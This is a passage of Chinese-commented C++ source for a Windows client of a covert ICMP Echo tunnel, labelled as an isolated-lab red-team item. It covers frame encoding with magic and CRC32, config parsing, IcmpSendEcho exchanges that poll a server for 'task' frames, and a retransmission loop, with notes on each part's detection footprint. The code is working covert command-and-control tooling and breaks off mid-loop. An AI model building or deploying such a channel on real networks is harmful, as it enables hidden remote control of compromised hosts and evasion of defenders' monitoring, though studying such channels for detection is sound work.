// ICMP_Echo载荷隧道.cpp 第 2/7 段：客户端 CRC32-IEEE 与自定义载荷帧编解码
// Frame：解码后的自定义帧视图副本；type/seq 为协议字段，data 独立拷贝避免引用外部缓冲区。
struct Frame { uint8_t type = 0; uint16_t seq = 0; std::vector<uint8_t> data; };
// crc32Ieee：按 IEEE 802.3 反射多项式 0xEDB88320 计算 CRC32（初值与末次均取反），与 Go crc32.ChecksumIEEE 一致。
// 输入 p/n（n 可为 0），返回 32 位校验值；仅作差错检测，不作安全认证。
uint32_t crc32Ieee(const uint8_t* p, size_t n) {
    uint32_t crc = 0xFFFFFFFFu;  // 初始寄存器全 1
    for (size_t i = 0; i < n; ++i) {
        crc ^= static_cast<uint32_t>(p[i]);  // 混入当前字节的 8 位
        for (int bit = 0; bit < 8; ++bit)
            // 反射算法：最低位为 1 时右移后异或反射多项式，否则仅右移
            crc = (crc & 1u) ? ((crc >> 1) ^ 0xEDB88320u) : (crc >> 1);
    }
    return crc ^ 0xFFFFFFFFu;  // 末次取反得到标准 IEEE 输出
}
// putBE16/getBE16/putBE32/getBE32：显式大端字节序读写，规避 C++ 结构体对齐与主机端序差异；p 须指向足够空间。
void putBE16(uint8_t* p, uint16_t v) { p[0] = static_cast<uint8_t>(v >> 8); p[1] = static_cast<uint8_t>(v & 0xFF); }
uint16_t getBE16(const uint8_t* p) { return static_cast<uint16_t>((uint16_t(p[0]) << 8) | uint16_t(p[1])); }
void putBE32(uint8_t* p, uint32_t v) {
    for (int i = 0; i < 4; ++i) p[i] = static_cast<uint8_t>((v >> (24 - 8 * i)) & 0xFF);
}
uint32_t getBE32(const uint8_t* p) {
    uint32_t v = 0;
    for (int i = 0; i < 4; ++i) v = (v << 8) | uint32_t(p[i]);
    return v;
}
// fixedDataLen：两端共用的固定演示 data 长度 = min(maxPayload-13, 128)；maxPayload 已在入口保证 >=64。
size_t fixedDataLen(size_t maxPayload) {
    size_t room = maxPayload - kFrameOverhead;
    return room < 128 ? room : 128;
}
// encodeFrame：把 type/seq/data 编码为完整自定义帧；输入 n 必须满足 9+n+4 <= maxPayload，否则返回空 vector。
// 成功时末尾 4B 写入前 9+n 字节的 CRC32 大端值；返回独立拥有的字节缓冲。
std::vector<uint8_t> encodeFrame(uint8_t type, uint16_t seq, const std::vector<uint8_t>& data,
                                 size_t maxPayload) {
    if (data.size() + kFrameOverhead > maxPayload || data.size() > 65535u) return {};
    std::vector<uint8_t> out(kFrameOverhead + data.size(), 0);
    std::memcpy(out.data(), kMagic, 4);        // 偏移 0..3：magic
    out[4] = type;                             // 偏移 4：type
    putBE16(out.data() + 5, seq);              // 偏移 5..6：payload seq 大端
    putBE16(out.data() + 7, static_cast<uint16_t>(data.size()));  // 偏移 7..8：data 长度
    if (!data.empty()) std::memcpy(out.data() + 9, data.data(), data.size());
    // 偏移 9+n..12+n：对 magic..data 末尾（9+n 字节）的 CRC32，大端写入
    putBE32(out.data() + 9 + data.size(), crc32Ieee(out.data(), 9 + data.size()));
    return out;
}
// decodeFrame：严格解析并校验整条自定义帧；out 仅在全部通过时写入，失败返回具体 Failure。
// 失败分类：长度越界/总长不符 E_FRAME(rc=3)；magic 或 CRC32 不符 E_VERIFY(rc=3)；不返回部分结果。
Failure decodeFrame(const uint8_t* p, size_t total, size_t maxPayload, Frame& out) {
    if (!p || total < kFrameOverhead)
        return makeFail(3, "E_FRAME", "frame shorter than 13-byte header+crc");
    if (total > maxPayload)
        return makeFail(3, "E_FRAME", "frame exceeds ICMP_MAX_PAYLOAD");
    if (std::memcmp(p, kMagic, 4) != 0)  // magic 偏移 0..3 逐字节比对
        return makeFail(3, "E_VERIFY", "magic mismatch");
    uint16_t declared = getBE16(p + 7);  // len 字段位于偏移 7..8
    if (declared != total - kFrameOverhead)
        return makeFail(3, "E_FRAME", "declared len differs from actual data bytes");
    uint32_t wantCrc = getBE32(p + 9 + declared);
    uint32_t gotCrc = crc32Ieee(p, 9 + declared);
    if (wantCrc != gotCrc)  // CRC32 覆盖前 9+len 字节，不含尾部自身 4 字节
        return makeFail(3, "E_VERIFY", "CRC32 mismatch");
    Frame tmp; tmp.type = p[4]; tmp.seq = getBE16(p + 5);
    tmp.data.assign(p + 9, p + 9 + declared);  // 深拷贝 data，与接收缓冲解耦
    out = std::move(tmp);
    return ok();
}
```
条件：见卡头前提；输入 `p` 指向可读内存且长度 `total` 由调用方边界检查保证；`maxPayload` 须先通过 64–1400 范围校验。
检测/噪声：无独立行为，随主流程（编解码、自检）触发；纯 CPU 内存运算，不调用系统 API、不产生遥测事件。

### 3. 客户端 UTF-8 校验与严格 JSON 对象解析

本段提供配置文件的编码与语法检查：`validUtf8` 拒绝截断序列、非法续字节、过长编码、代理区与超 U+10FFFF 码点；`JsonObjParser` 解析顶层 JSON 对象到 `map<string, JVal>`，拒绝 BOM（由调用方预检）、重复键、裸控制字符、非法转义、非 RFC 8259 数字与尾随内容。为保持配置解析器紧凑，字符串只接受 `" \ / b f n r t` 标准单字符转义，出现 `\uXXXX` 按 `E_JSON` 拒绝（本卡字段均为 ASCII，已在正文声明）。

```cpp
// ICMP_Echo载荷隧道.cpp 第 3/7 段：客户端 UTF-8 校验与严格 JSON 对象解析
// validUtf8：按 RFC 3629 校验字节串；输入 s，返回 true 表示编码完整合法，false 表示存在非法或截断序列。
bool validUtf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接跳过
        size_t n = (c >= 0xC2 && c <= 0xDF) ? 2 : (c >= 0xE0 && c <= 0xEF) ? 3 :
                   (c >= 0xF0 && c <= 0xF4) ? 4 : 0;
        if (n == 0 || i + n > s.size()) return false;  // 首字节模式非法或剩余长度不足
        for (size_t k = 1; k < n; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        // 拒绝过长编码与代理区/超范围码点的首字节-次字节组合
        unsigned char c1 = static_cast<unsigned char>(s[i + 1]);
        if ((c == 0xE0 && c1 < 0xA0) || (c == 0xED && c1 >= 0xA0) ||
            (c == 0xF0 && c1 < 0x90) || (c == 0xF4 && c1 >= 0x90)) return false;
        i += n;
    }
    return true;
}
// JVal：顶层字段值；isString 区分 JSON 字符串与其他字面量（数字存原始十进制文本），供类型核对。
struct JVal { bool isString = false; std::string text; };
// JsonObjParser：最小严格 JSON 解析器；s 为外部配置文本引用，生命周期须长于解析器实例。
class JsonObjParser {
public:
    explicit JsonObjParser(const std::string& s) : s_(s) {}
    // parse：校验整个文本恰好为一个 JSON 顶层对象并填入 out；语法错/重复键/非对象返回 false 并写 err。
    bool parse(std::map<std::string, JVal>& out, std::string& err) {
        ws();
        if (!eat('{')) { err = "top-level JSON must be an object"; return false; }
        ws();
        if (!eat('}')) {  // 非空对象才逐对读取键值；空对象 {} 直接跳到收尾与尾随检查
            for (;;) {
                ws(); std::string key;
                if (!str(key)) { err = "invalid object key"; return false; }
                if (out.count(key)) { err = "duplicate object key"; return false; }
                ws();
                if (!eat(':')) { err = "missing ':' after key"; return false; }
                ws(); JVal v;
                if (!val(v, 1)) { err = "invalid JSON value"; return false; }
                out[key] = std::move(v);
                ws();
                if (eat('}')) break;
                if (!eat(',')) { err = "expected ',' or '}'"; return false; }
            }
        }
        ws();
        if (p_ != s_.size()) { err = "trailing content after top-level object"; return false; }  // 空对象同样查尾随内容
        return true;
    }
private:
    const std::string& s_; size_t p_ = 0;  // s_ 原文引用与当前解析游标 p_
    void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\n' || s_[p_] == '\r')) ++p_; }
    bool eat(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }
    // str：解析 RFC 8259 双引号字符串；未闭合、裸控制字符、\u 或未知转义返回 false。
    bool str(std::string& out) {
        if (!eat('"')) return false;
        out.clear();
        while (p_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 控制字符必须转义
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p_ >= s_.size()) return false;
            char e = s_[p_++];
            const char* rep = (e == '"') ? "\"" : (e == '\\') ? "\\" : (e == '/') ? "/" :
                              (e == 'b') ? "\b" : (e == 'f') ? "\f" : (e == 'n') ? "\n" :
                              (e == 'r') ? "\r" : (e == 't') ? "\t" : nullptr;
            if (!rep) return false;  // 包含 \u 在内的未支持转义统一判语法错
            out += rep;
        }
        return false;
    }
    // val：校验并提取字符串、十进制数、true/false/null 或嵌套复合值；depth>32 拒绝防栈耗尽。
    bool val(JVal& out, int depth) {
        if (depth > 32 || p_ >= s_.size()) return false;
        char c = s_[p_]; out.isString = (c == '"'); out.text.clear();
        if (out.isString) return str(out.text);
        if (c == '{') {  // 嵌套未知字段对象：仅递归校验语法
            ++p_; ws(); if (eat('}')) return true;
            for (;;) {
                std::string k; ws(); if (!str(k)) return false; ws();
                if (!eat(':')) return false; ws(); JVal child;
                if (!val(child, depth + 1)) return false; ws();
                if (eat('}')) return true; if (!eat(',')) return false;
            }
        }
        if (c == '[') {  // 嵌套数组：同样递归校验元素语法
            ++p_; ws(); if (eat(']')) return true;
            for (;;) {
                JVal child; ws(); if (!val(child, depth + 1)) return false; ws();
                if (eat(']')) return true; if (!eat(',')) return false;
            }
        }
        size_t start = p_;  // 数字或字面量起始位置
        if (c == '-') ++p_;
        if (p_ < s_.size() && s_[p_] == '0') ++p_;  // 0 后不得紧跟数字（禁前导零）
        else { size_t d0 = p_; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; if (p_ == d0) p_ = start; }
        if (p_ > start && (s_[start] != '-' || p_ > start + 1)) {
            // 已消费十进制整数部分；继续校验可选小数与指数
            if (p_ < s_.size() && s_[p_] == '.') {
                ++p_; size_t f0 = p_; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
                if (p_ == f0) return false;
            }
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {
                ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
                size_t e0 = p_; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
                if (p_ == e0) return false;
            }
            out.text = s_.substr(start, p_ - start); return true;
        }
        p_ = start;  // 回退重试 true/false/null 字面量
        const char* lits[3] = {"true", "false", "null"};
        for (const char* lit : lits) { size_t n = std::strlen(lit); if (s_.compare(p_, n, lit) == 0) { p_ += n; out.text = lit; return true; } }
        return false;
    }
};
```
条件：见卡头前提；配置文本已由调用方验证为无 BOM、合法 UTF-8 且 ≤1 MiB；解析器持有原文引用，调用期间不得修改或销毁原文。
检测/噪声：无独立行为，随配置加载触发；纯内存解析，不产生文件或网络事件。

### 4. 客户端命令行解析与四层配置合并校验

本段定义 `Options`（CLI 原始值与显式配置标记）、`ClientConfig`（合并校验后的最终参数）、`parseU32Strict`、`parseIpv4Literal`（直接产出小端 x64 的 `IPAddr` 网络字节序值）和 `loadAndMerge`（`命令行 > CSKF_* 环境变量 > JSON > 编译宏`）。字段 JSON 类型不符或环境变量数字解析失败返回 `E_VERIFY`（退出 3），最终取值越界或格式非法返回 `E_ARG`（退出 1），显式配置文件缺失返回 `E_ARG`（退出 1）、读取被拒返回 `E_PERM`（退出 4）。

```cpp
// ICMP_Echo载荷隧道.cpp 第 4/7 段：客户端命令行解析与四层配置合并校验
// Options：保存命令行解析结果；cli 键为 JSON 字段名，含非占位符专有项 interval_ms/rounds/max_attempts。
struct Options {
    std::string configPath = CSKF_CONFIG_DEFAULT;
    bool explicitConfig = false, selftest = false, help = false, varySize = false;
    std::map<std::string, std::string> cli;
};
// ClientConfig：四层合并并通过全部校验后的客户端配置；serverIp 已转为 IPAddr 网络字节序。
struct ClientConfig {
    std::string serverIpText, logLevel;
    IPAddr serverIp = 0;
    uint32_t timeoutMs = 0, maxPayload = 0, intervalMs = 0, rounds = 0, maxAttempts = 0;
    bool varySize = false;
};
enum class CliResult { kOk, kHelp, kError };
// parseU32Strict：仅接受无符号十进制数字且禁前导零（单字符 "0" 除外），防溢出；失败返回 false 不改 out。
bool parseU32Strict(const std::string& s, uint32_t& out) {
    if (s.empty() || s.size() > 10 || (s.size() > 1 && s[0] == '0')) return false;
    uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<uint64_t>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<uint32_t>(v); return true;
}
// parseIpv4Literal：解析严格 IPv4 点分十进制（4 段、0–255、非 0 禁前导零）为 IPAddr。
// Windows x64 小端内存中 in_addr 首字节在低地址，因此值 = b0|(b1<<8)|(b2<<16)|(b3<<24) 即网络字节序。
bool parseIpv4Literal(const std::string& s, IPAddr& out) {
    uint32_t oct[4] = {}; int idx = 0; size_t pos = 0;
    while (pos < s.size() && idx < 4) {
        size_t dot = s.find('.', pos);
        std::string part = s.substr(pos, dot == std::string::npos ? std::string::npos : dot - pos);
        uint32_t v = 0;
        if (!parseU32Strict(part, v) || v > 255u || part.size() > 3) return false;
        oct[idx++] = v;
        if (dot == std::string::npos) { pos = s.size(); break; }
        pos = dot + 1;
    }
    if (idx != 4 || pos != s.size()) return false;  // 必须恰好 4 段且无残余分隔符
    out = static_cast<IPAddr>(oct[0] | (oct[1] << 8) | (oct[2] << 16) | (oct[3] << 24));
    return true;
}
// printUsage：向 stdout 输出客户端用法与权限/自检边界；无输入与失败分支。
void printUsage() {
    std::printf("ICMP Echo payload tunnel client (R-C2X-63, isolated lab only)\n"
                "  --config <file> --icmp-server-ip <ipv4> --icmp-timeout-ms <ms> --icmp-max-payload <bytes>\n"
                "  --log-level DEBUG|INFO|WARN|ERROR --interval-ms <ms> --rounds <n> --max-attempts <1..4>\n"
                "  --vary-size --selftest --help\n");
}
// parseCli：扫描 argv；--config 与 --icmp-* 等进入对应层，未知参数或缺值返回 kError（调用方退出 1）。
CliResult parseCli(int argc, char** argv, Options& o, std::string& err) {
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--help") { o.help = true; return CliResult::kHelp; }
        if (a == "--selftest") { o.selftest = true; continue; }
        if (a == "--vary-size") { o.varySize = true; continue; }
        if (i + 1 >= argc) { err = "missing value for " + a; return CliResult::kError; }
        std::string val = argv[++i];
        if (a == "--config") { o.configPath = val; o.explicitConfig = true; continue; }
        std::string key;
        if (a == "--icmp-server-ip") key = "icmp_server_ip";
        else if (a == "--icmp-timeout-ms") key = "icmp_timeout_ms";
        else if (a == "--icmp-max-payload") key = "icmp_max_payload";
        else if (a == "--log-level") key = "log_level";
        else if (a == "--interval-ms") key = "interval_ms";
        else if (a == "--rounds") key = "rounds";
        else if (a == "--max-attempts") key = "max_attempts";
        else { err = "unknown client argument: " + a; return CliResult::kError; }
        o.cli[key] = val;  // 同一参数重复出现时后值覆盖前值（命令行内部最后一次生效）
    }
    return CliResult::kOk;
}
// lookupLayer：按 CLI > CSKF_<大写键> > JSON 字段 > 编译宏 取字符串值；返回 3=CLI、1=环境变量、2=JSON、0=宏默认、-1=JSON 类型错。
int lookupLayer(const Options& o, const std::map<std::string, JVal>& json, const std::string& key,
                std::string& out, const char* macroDef) {
    auto ci = o.cli.find(key);
    if (ci != o.cli.end()) { out = ci->second; return 3; }
    std::string envName = "CSKF_";
    for (char c : key) envName += static_cast<char>(std::toupper(static_cast<unsigned char>(c)));
    const char* ev = std::getenv(envName.c_str());
    if (ev && *ev) { out = ev; return 1; }
    auto ji = json.find(key);
    if (ji != json.end()) {
        if (!ji->second.isString) return -1;  // 字符串参数在 JSON 里写成数字/布尔/null 判 E_VERIFY
        out = ji->second.text; return 2;
    }
    out = macroDef; return 0;
}
// resolveU32：CLI 十进制解析失败归 E_ARG(badCli)，JSON 浮点/非 uint 词法或环境变量解析失败归 E_VERIFY(badVerify)。
uint32_t resolveU32(const Options& o, const std::map<std::string, JVal>& json, const std::string& key,
                    uint32_t defVal, bool& badVerify, bool& badCli) {
    std::string v, defText = std::to_string(defVal);
    int st = lookupLayer(o, json, key, v, defText.c_str());
    if (st < 0) { badVerify = true; return 0; }
    if (st == 0) return defVal;  // 命中编译期默认直接返回整型值
    uint32_t n = 0;
    if (!parseU32Strict(v, n)) { if (st == 3) badCli = true; else badVerify = true; return 0; }
    return n;
}
// loadAndMerge：读取并校验 JSON 文件、合并四层参数并做范围与 IPv4 格式校验；返回 rc=0 或 1/3/4。
Failure loadAndMerge(Options& o, ClientConfig& cfg) {
    const char* envCfg = std::getenv("CSKF_CONFIG");
    std::string cfgPath = o.configPath;
    if (!o.explicitConfig && envCfg && *envCfg) { cfgPath = envCfg; o.explicitConfig = true; }
    std::map<std::string, JVal> json;
    FILE* fp = std::fopen(cfgPath.c_str(), "rb");
    if (!fp) {
        if (errno == EACCES) return makeFail(4, "E_PERM", "config file read denied");
        if (o.explicitConfig) return makeFail(1, "E_ARG", "explicit config file not found or unreadable");
        emitLog(2, "WARN", "config.load", 1, "default config missing; skipped", "E_ARG: default ./cskf.json absent");
    } else {
        std::string text; char buf[4096]; size_t n = 0; bool tooBig = false;
        while ((n = std::fread(buf, 1, sizeof(buf), fp)) > 0) {
            text.append(buf, n);
            if (text.size() > kMaxCfgBytes) { tooBig = true; break; }
        }
        bool ioErr = std::ferror(fp) != 0; std::fclose(fp);
        if (tooBig) return makeFail(3, "E_JSON", "config exceeds 1 MiB limit");
        if (ioErr) return makeFail(3, "E_JSON", "config read error");
        if (text.size() >= 3 && static_cast<uint8_t>(text[0]) == 0xEF &&
            static_cast<uint8_t>(text[1]) == 0xBB && static_cast<uint8_t>(text[2]) == 0xBF)
            return makeFail(3, "E_JSON", "UTF-8 BOM is not allowed");
        if (text.empty() || !validUtf8(text)) return makeFail(3, "E_JSON", "config empty or invalid UTF-8");
        std::string perr;
        if (!JsonObjParser(text).parse(json, perr)) return makeFail(3, "E_JSON", perr);
    }
    // 字符串层合并与类型核对：非字符串 JSON 值返回 E_VERIFY(3)
    if (lookupLayer(o, json, "icmp_server_ip", cfg.serverIpText, CSKF_ICMP_SERVER_IP_DEFAULT) < 0 ||
        lookupLayer(o, json, "log_level", cfg.logLevel, CSKF_LOG_LEVEL_DEFAULT) < 0)
        return makeFail(3, "E_VERIFY", "string config field type mismatch");
    bool badVerify = false, badCli = false;
    cfg.timeoutMs = resolveU32(o, json, "icmp_timeout_ms", CSKF_ICMP_TIMEOUT_MS_DEFAULT, badVerify, badCli);
    cfg.maxPayload = resolveU32(o, json, "icmp_max_payload", CSKF_ICMP_MAX_PAYLOAD_DEFAULT, badVerify, badCli);
    uint32_t interval = 5000, rounds = 3, maxAtt = 4;
    auto optU32 = [&](const char* k, uint32_t def, uint32_t& dst) {
        auto it = o.cli.find(k);
        if (it == o.cli.end()) { dst = def; return; }
        if (!parseU32Strict(it->second, dst)) badCli = true;
    };
    optU32("interval_ms", 5000, interval); optU32("rounds", 3, rounds); optU32("max_attempts", 4, maxAtt);
    if (badVerify || badCli)
        return makeFail(badVerify ? 3 : 1, badVerify ? "E_VERIFY" : "E_ARG", "numeric config malformed or wrong type");
    if (!parseIpv4Literal(cfg.serverIpText, cfg.serverIp))
        return makeFail(1, "E_ARG", "icmp_server_ip must be a strict IPv4 literal");
    int lv = levelOf(cfg.logLevel.c_str());
    if (lv < 0 || cfg.timeoutMs < 100 || cfg.timeoutMs > 10000 || cfg.maxPayload < 64 ||
        cfg.maxPayload > 1400 || interval < 200 || interval > 60000 || rounds > 10000 || maxAtt < 1 || maxAtt > 4)
        return makeFail(1, "E_ARG", "config value out of allowed range");
    g_logLevel = lv; cfg.intervalMs = interval; cfg.rounds = rounds; cfg.maxAttempts = maxAtt;
    cfg.varySize = o.varySize;
    return ok();
}
```
条件：见卡头前提；客户端 `--max-attempts` 上限锁死为 4（首次 1 + 重传 ≤3）；配置读取阶段尚未打开任何 ICMP 句柄。
检测/噪声：配置文件读取仅在传入路径上产生一次普通文件读；`config.load` 的 WARN 日志带 `rc=1` 表示「默认配置缺失已跳过」，不代表进程退出 1（进程后续仍按合并结果运行）。

### 5. 客户端 IcmpCreateFile 句柄守卫与单次 IcmpSendEcho 三重校验

本段封装 ICMP 句柄 RAII 守卫 `IcmpHandleGuard`、Win32 错误码到 D02 短码映射 `mapIcmpWinErr` 和单次收发 `exchangeOnce`。`exchangeOnce` 把清单行调用链完整落地：调用 `IcmpSendEcho` → 处理返回 0 的 `GetLastError()` → 按 `count` 遍历 `ICMP_ECHO_REPLY` 并用 `memcpy` 拷出结构体 → 校验 `Status == IP_SUCCESS`、`Data`/`DataSize` 边界、自定义帧 magic/CRC/len、`type==0x02` 与 `seq` 匹配。失败只返回 `Failure` 不抛异常，便于上层做精确重传。

```cpp
// ICMP_Echo载荷隧道.cpp 第 5/7 段：客户端 IcmpCreateFile 句柄守卫与单次 IcmpSendEcho 三重校验
// IcmpHandleGuard：独占持有 IcmpCreateFile 返回的 HANDLE，析构用 IcmpCloseHandle 释放（禁止 CloseHandle）。
struct IcmpHandleGuard {
    HANDLE h = nullptr;
    explicit IcmpHandleGuard(HANDLE v) : h(v) {}
    ~IcmpHandleGuard() { if (h && h != INVALID_HANDLE_VALUE) IcmpCloseHandle(h); }
    IcmpHandleGuard(const IcmpHandleGuard&) = delete;
    IcmpHandleGuard& operator=(const IcmpHandleGuard&) = delete;
};
// mapIcmpWinErr：把 GetLastError 的 Win32 码映射为 D02 Failure；超时报 E_TIMEOUT(2)，权限拒绝报 E_PERM(4)，其余 E_NET(2)。
Failure mapIcmpWinErr(DWORD e, const char* api) {
    std::string base = std::string(api) + " failed win32=" + std::to_string(static_cast<unsigned long>(e));
    if (e == 11010 /*IP_REQ_TIMED_OUT*/ || e == 1460 /*ERROR_TIMEOUT*/ || e == 10060 /*WSAETIMEDOUT*/)
        return makeFail(2, "E_TIMEOUT", base);
    if (e == 5 /*ERROR_ACCESS_DENIED*/ || e == 10013 /*WSAEACCES*/ || e == 1314 /*ERROR_PRIVILEGE_NOT_HELD*/)
        return makeFail(4, "E_PERM", base);
    return makeFail(2, "E_NET", base);
}
// exchangeOnce：执行一次 IcmpSendEcho 并寻找第一条完全合法的任务应答；replyBuf 由外层分配并复用以减少堆分配。
// 输入 req 已编码且 <=maxPayload、replyBuf 容量 >= sizeof(ICMP_ECHO_REPLY)+maxPayload+256；成功返回 rc=0 并填 taskOut/rttOut。
// 失败返回 Failure：Status 非 0/网络错误为 rc=2，magic/CRC/len/type/seq 不符为 rc=3（可重传），权限拒绝 rc=4（不可重传）。
Failure exchangeOnce(HANDLE hIcmp, const ClientConfig& cfg, uint16_t seq,
                     const std::vector<uint8_t>& req, std::vector<uint8_t>& replyBuf,
                     Frame& taskOut, ULONG& rttOut) {
    std::memset(replyBuf.data(), 0, replyBuf.size());  // 清缓冲便于检查 API 实际写入长度
    // RequestOptions 传 nullptr（默认 TTL/TOS），Timeout 为 <ICMP_TIMEOUT_MS> 毫秒；RequestSize 不超过 1400B。
    DWORD count = IcmpSendEcho(hIcmp, cfg.serverIp, const_cast<uint8_t*>(req.data()),
                               static_cast<WORD>(req.size()), nullptr, replyBuf.data(),
                               static_cast<DWORD>(replyBuf.size()), cfg.timeoutMs);
    if (count == 0) return mapIcmpWinErr(GetLastError(), "IcmpSendEcho");  // 无应答时立即读 GetLastError
    Failure last = makeFail(2, "E_NET", "reply count >0 but no acceptable frame");  // 记录最近一个被拒原因
    size_t offset = 0;  // 多回包防御性扫描偏移；同步 IcmpSendEcho 正常情况 count==1
    for (DWORD i = 0; i < count; ++i) {
        if (offset + sizeof(ICMP_ECHO_REPLY) > replyBuf.size()) {
            last = makeFail(3, "E_VERIFY", "reply struct exceeds reply buffer"); break;
        }
        // 用 memcpy 拷入对齐的局部结构体，避免按非 8 字节对齐偏移直接解引用指针结构体
        ICMP_ECHO_REPLY rep{}; std::memcpy(&rep, replyBuf.data() + offset, sizeof(rep));
        // 下一回包起始位置按 8 字节对齐推进，且后续循环顶部仍检查未越界
        size_t step = sizeof(ICMP_ECHO_REPLY) + static_cast<size_t>(rep.DataSize);
        offset = (offset + step + 7u) & ~static_cast<size_t>(7);
        // 第一重校验：Status 必须为 IP_SUCCESS(0)，非 0 状态码不作为成功载荷
        if (rep.Status != IP_SUCCESS) {
            last = makeFail(2, "E_NET", "ICMP_ECHO_REPLY.Status=" + std::to_string(rep.Status) + " != IP_SUCCESS");
            continue;
        }
        // 第二重校验：Data 指针与 DataSize 必须整体落在 replyBuf 有效字节范围内，防越界读
        uintptr_t b0 = reinterpret_cast<uintptr_t>(replyBuf.data());
        uintptr_t b1 = b0 + replyBuf.size(), d0 = reinterpret_cast<uintptr_t>(rep.Data);
        if (!rep.Data || d0 < b0 || d0 > b1 || static_cast<uintptr_t>(rep.DataSize) > (b1 - d0)) {
            last = makeFail(3, "E_VERIFY", "reply Data/DataSize out of buffer bounds"); continue;
        }
        // 第三重校验：自定义帧 magic、len、CRC32 与长度上限（decodeFrame 内部完成）
        Frame f; Failure df = decodeFrame(static_cast<const uint8_t*>(rep.Data), rep.DataSize, cfg.maxPayload, f);
        if (df.rc != 0) { last = df; continue; }
        // 内核普通 Echo Reply 会回显上行 type=0x01 载荷，这里用 type==0x02 把它排除
        if (f.type != kTypeTask) { last = makeFail(3, "E_TYPE", "reply frame type != 0x02 (kernel plain echo?)"); continue; }
        // 迟到的上一轮应答 seq 不等于当前 seq，不能当作本轮成功
        if (f.seq != seq) { last = makeFail(3, "E_VERIFY", "reply payload seq mismatch"); continue; }
        taskOut = std::move(f); rttOut = rep.RoundTripTime;  // 记录 RoundTripTime 供日志观测
        return ok();
    }
    return last;
}
```
条件：见卡头前提；调用前须已通过 `IcmpCreateFile` 获得句柄，且 `<ICMP_MAX_PAYLOAD>` 通过 64–1400 校验使 `replyBuf` 容量充足。
检测/噪声：`IcmpSendEcho` 产生出站 ICMP Echo Request（type=8）与入站 Echo Reply（type=0）网络流量；请求载荷偏移 0–3 为固定 `CSKF` magic，payload seq 在偏移 5–6，本函数本身不创建子进程、不写文件、不加载额外 DLL。

### 6. 客户端休眠切片、重传换 seq 主循环

本段实现控制台停止信号处理、可中断分片休眠 `waitInterruptible`、payload `seq` 递增回绕 `nextSeq` 和主循环 `runClientLoop`。`runClientLoop` 打开 `IcmpCreateFile` 句柄后按轮次发送：每轮内部最多执行 `--max-attempts`（默认 4 = 首次 + 重传 ≤3 次）次 `exchangeOnce`；`E_PERM` 立即返回退出码 4，其余失败重传同一帧同一 `seq`，重传耗尽或本轮成功后推进 `seq` 并按 `--interval-ms` 休眠。上行 `data` 为确定性测试字节，不含任何主机或命令信息。

```cpp
// ICMP_Echo载荷隧道.cpp 第 6/7 段：客户端休眠切片、重传换 seq 主循环
// consoleCtrlHandler：控制台 Ctrl+C/Ctrl+Break 处理函数；只置原子停止标志不做 I/O，其他事件交回系统默认处理。
BOOL WINAPI consoleCtrlHandler(DWORD type) {
    if (type == CTRL_C_EVENT || type == CTRL_BREAK_EVENT) { g_stop.store(true); return TRUE; }
    return FALSE;
}
// waitInterruptible：把长等待切成 <=200ms 小片 Sleep，收到 g_stop 提前返回；ms 单位为毫秒。
void waitInterruptible(uint32_t ms) {
    while (ms > 0 && !g_stop.load()) {
        uint32_t slice = ms < kSleepSliceMs ? ms : kSleepSliceMs;
        Sleep(slice); ms -= slice;
    }
}
// nextSeq：payload seq 在 1..65535 内递增，65535 后回绕到 1（跳过 0）；返回下一个 seq 值。
uint16_t nextSeq(uint16_t seq) { return seq == 65535u ? static_cast<uint16_t>(1) : static_cast<uint16_t>(seq + 1); }
// runClientLoop：执行客户端轮询与重传换 seq 逻辑；正常结束/Ctrl+C 返回 E_OK(0)，权限失败返回 E_PERM(4)，句柄打开失败返回 E_NET/E_PERM。
Failure runClientLoop(const ClientConfig& cfg) {
    HANDLE rawH = IcmpCreateFile();  // 打开 ICMP 句柄；失败返回 NULL 或 INVALID_HANDLE_VALUE
    if (!rawH || rawH == INVALID_HANDLE_VALUE)
        return mapIcmpWinErr(GetLastError(), "IcmpCreateFile");
    IcmpHandleGuard guard(rawH);  // RAII 确保所有 return 路径都调用 IcmpCloseHandle
    SetConsoleCtrlHandler(consoleCtrlHandler, TRUE);  // 注册控制台信号，进程退出时系统回收
    emitLog(1, "INFO", "icmp.handle_open", 0, "IcmpCreateFile handle opened");
    std::vector<uint8_t> replyBuf(sizeof(ICMP_ECHO_REPLY) + cfg.maxPayload + 256, 0);  // 满足 SDK 最小 ReplySize 余量
    // 起始 seq 取运行时易变值落在 1..60000，降低跨进程重启撞服务端旧去重缓存的概率
    uint16_t seq = static_cast<uint16_t>((GetTickCount64() % 60000ULL) + 1ULL);
    for (uint32_t round = 1; !g_stop.load() && (cfg.rounds == 0 || round <= cfg.rounds); ++round) {
        size_t fullLen = fixedDataLen(cfg.maxPayload);  // 默认固定 data 长度（默认 128B）
        size_t dataLen = cfg.varySize ? (1 + ((round * 17) % fullLen)) : fullLen;  // --vary-size 对照用变长
        std::vector<uint8_t> probe(dataLen);  // 确定性测试字节，不含命令输出、主机名或敏感数据
        for (size_t i = 0; i < dataLen; ++i) probe[i] = static_cast<uint8_t>((i * 31 + seq) & 0xFF);
        std::vector<uint8_t> req = encodeFrame(kTypeProbe, seq, probe, cfg.maxPayload);
        if (req.empty()) return makeFail(3, "E_FRAME", "failed to encode probe within ICMP_MAX_PAYLOAD");
        for (uint32_t attempt = 1; attempt <= cfg.maxAttempts && !g_stop.load(); ++attempt) {
            long long t0 = nowMs(); Frame task; ULONG rtt = 0;
            Failure f = exchangeOnce(rawH, cfg, seq, req, replyBuf, task, rtt);
